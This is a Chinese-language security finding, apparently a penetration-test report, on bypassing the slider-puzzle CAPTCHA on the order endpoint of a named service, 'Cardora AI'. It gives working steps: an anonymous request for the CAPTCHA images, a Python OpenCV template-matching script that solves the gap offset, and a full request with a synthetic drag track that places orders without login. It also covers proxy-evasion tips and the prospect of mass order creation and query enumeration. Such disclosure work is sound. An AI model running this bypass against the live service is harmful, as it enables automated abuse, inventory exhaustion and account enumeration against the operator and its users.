# Cardora AI（Haze Card AI）下单滑块拼图验证码离线自动破解

## 一句话

`POST /api/recharge-orders/captcha` 无需任何凭据即返回 320x160 背景图与 48x48 拼图块的**完整原始 PNG（base64）**，未做切割提示/噪点/旋转；缺口 x 可用灰度模板匹配一次性算出。建单接口只校验客户端自报的 `captchaPosition / captchaDuration / captchaTrack` 三个值，且不校验轨迹是否像人类滑动，机器合成 40 点轨迹一次通过。叠加「建单不需要登录态（返回 customerUserId=null，归属仅靠 contact 字段）」，下单反自动化控制完全失效。

## 前置条件

- 目标 API 域可达（本实例 `cardora-ai.<主域>`），零账号 / 零 Cookie / 零 Token；
- python3 + requests（或 curl）+ Pillow + opencv-python（cv2）+ numpy；
- 必须 `--noproxy '*'` / `requests trust_env=False` 直连；该域 443 经平台 mitm 代理 TLS 握手会被中断（故无 traffic_id），走代理易得假阴性；
- 一个在售 `productId`（可从公开商品/catalog 接口取）。

## 复现步骤

### 1) 匿名取验证码素材

```http
POST /api/recharge-orders/captcha HTTP/1.1
Host: <api-host>
Content-Type: application/json
Origin: https://<api-host>

{}
```

判据：HTTP 200，`data` 含

- `captchaId`（uuid，一次性）
- `backgroundImageData`: `data:image/png;base64,...`（本例 320x160）
- `pieceImageData`: `data:image/png;base64,...`（本例 48x48）
- `imageWidth` / `imageHeight` / `pieceWidth` / `pieceY`

关键点：图片是可直接比对的干净原图，**没有切割遮罩、噪点、旋转或缩放扰动**。

### 2) 离线求解缺口 x

```python
import base64, io, cv2, numpy as np
from PIL import Image

def b64(d):  # data:image/png;base64,....
    return base64.b64decode(d.split(',', 1)[1])

bg = np.array(Image.open(io.BytesIO(b64(backgroundImageData))).convert('RGB'))
pc = Image.open(io.BytesIO(b64(pieceImageData))).convert('RGBA')
pa = np.array(pc)
mask = (pa[:, :, 3] > 10).astype(np.uint8) * 255

res = cv2.matchTemplate(
    cv2.cvtColor(bg, cv2.COLOR_RGB2GRAY),
    cv2.cvtColor(pa[:, :, :3], cv2.COLOR_RGB2GRAY),
    cv2.TM_CCOEFF_NORMED, mask=mask)

row = res[pieceY]                 # 只在 pieceY 行取峰值，无需全图搜索
x = int(np.argmax(row)); score = float(row[x])
print(x, score)
```

实测（y=81 行）：`x=248, score=0.9483`；次优 `x=249, score=0.8639`，区分度足够。

### 3) 合成轨迹并匿名建单

轨迹格式：逗号分隔的 `x:ms`，x 为相对起点的位移（px），必须单调走到终点并停在目标 x。

前端语义（从 `ProductDetailView-*.js` chunk 还原）：`P = Math.round(i/n*(imageWidth-pieceWidth))`；前端仅要求 `duration >= 250` 且点数 `>= 3`。**服务端不校验步长、间隔、加速度，也不做轨迹形态/人类行为检测。**

```http
POST /api/recharge-orders HTTP/1.1
Host: <api-host>
Content-Type: application/json
Origin: https://<api-host>

{"productId":"<在售 productId>","contact":"<自有邮箱>","queryPassword":"<自设查询口令>","paymentMethod":"DULUPAY_ALIPAY","useBalance":false,"invoiceRequired":false,"captchaId":"<上一步 captchaId>","captchaPosition":248,"captchaDuration":1262,"captchaTrack":"0:0,5:36,8:66,16:102,20:125,27:147,33:189,42:220,51:244,60:274,65:295,72:317,81:340,90:378,97:402,104:437,113:465,116:500,119:522,124:540,129:583,134:603,142:629,148:657,152:684,161:704,167:735,176:768,184:796,192:823,200:851,208:881,216:912,224:940,232:968,240:1002,248:1180,248:1262"}
```

判据：HTTP 200

```json
{"code":0,"message":"success","data":{
  "id":7392,"orderNo":"CO757859251912704","productName":"...",
  "unitPrice":50.00,"amount":50.00,"status":"PENDING","paymentStatus":"WAIT_PAY",
  "customerUserId":null,"account":"<contact>","cardContent":null,
  "paymentToken":"...","payExpiredAt":"..."}}
```

实测：合成 40 点轨迹（步长 3–9px、相邻间隔 18–45ms）一次通过并成功建单。

### 4) 阴性对照（证明校验面就是这三个参数）

不带 captcha 三参数直接建单：

```json
{"code":400,"message":"请先完成滑块拼图验证"}
```

## 判据

1. captcha 接口零凭据返回可解码的完整背景图与拼图块（不是切片后的碎片、不是加了噪点/旋转的图）；
2. 离线模板匹配能给出高区分度峰值（本例 0.948 vs 次优 0.864）；
3. 用机器合成轨迹 + 自报 position/duration 能成功建单；
4. 去掉三参数即被拒 → 服务端校验面仅此三项。

## 失败时的常见原因

1. **走平台代理**：该域 TLS 握手被中断或响应被改写 → 先 `curl -k --noproxy '*'` 直连自证，这是最大假阴性来源。
2. **模板匹配用 RGB 原值而非灰度 + alpha mask**：背景有同色纹理时分数掉到无法区分；必须 `mask = alpha>10`。
3. **全图 argmax 而非限定 pieceY 行**：背景同形纹理可能错位；优先取 `pieceY` 行峰值。
4. **轨迹终点与 captchaPosition 不一致，或 duration < 250 / 点数 < 3**：前端门槛也会拦。
5. **captchaId 过期或已被消费**：重新取一次。
6. **商品下架 / 库存为 0**：换一个在售 productId。

## 影响

- 下单接口完全无鉴权 + 无人类行为校验 → 可脚本化批量建单，占用库存与订单号空间。
- 建单返回 `customerUserId=null`，订单归属仅靠 `contact` 字段 → 可批量制造 contact+queryPassword 组合，用于对 `/api/recharge-orders/query` 的枚举面。
- 验证码素材零鉴权下发，等于把答案直接交给客户端，反自动化控制整体失效。

## 边界

仅新建 1 笔自有待付订单（未真实付款），未触碰他人订单与资金。